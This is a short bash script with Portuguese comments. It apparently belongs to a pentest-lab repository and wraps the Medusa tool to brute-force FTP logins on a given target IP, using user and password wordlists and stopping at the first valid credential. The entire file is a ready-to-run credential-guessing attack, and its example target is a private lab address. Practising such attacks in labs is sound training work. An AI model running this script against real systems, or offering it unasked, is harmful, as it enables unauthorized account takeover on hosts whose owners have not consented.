#!/usr/bin/env bash
# ==============================================================================
# 02_ftp_bruteforce.sh - Ataque de força bruta em FTP com Medusa
# Uso: ./02_ftp_bruteforce.sh <IP_ALVO>
# ==============================================================================
set -euo pipefail

TARGET_IP="${1:-}"
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="$(dirname "$SCRIPT_DIR")"
USERS_FILE="$REPO_ROOT/wordlists/users.txt"
PASS_FILE="$REPO_ROOT/wordlists/passwords.txt"

if [[ -z "$TARGET_IP" ]]; then
  echo "Uso: $0 <IP_ALVO>"
  echo "Exemplo: $0 192.168.56.102"
  exit 1
fi

echo "[*] Executando força bruta FTP contra $TARGET_IP..."
echo "[*] Wordlist de usuários: $USERS_FILE"
echo "[*] Wordlist de senhas:   $PASS_FILE"

# -h: host alvo | -U: lista de usuários | -P: lista de senhas
# -M: módulo (ftp) | -t: threads paralelas | -f: parar ao encontrar a primeira credencial válida
medusa -h "$TARGET_IP" -U "$USERS_FILE" -P "$PASS_FILE" -M ftp -t 4 -f
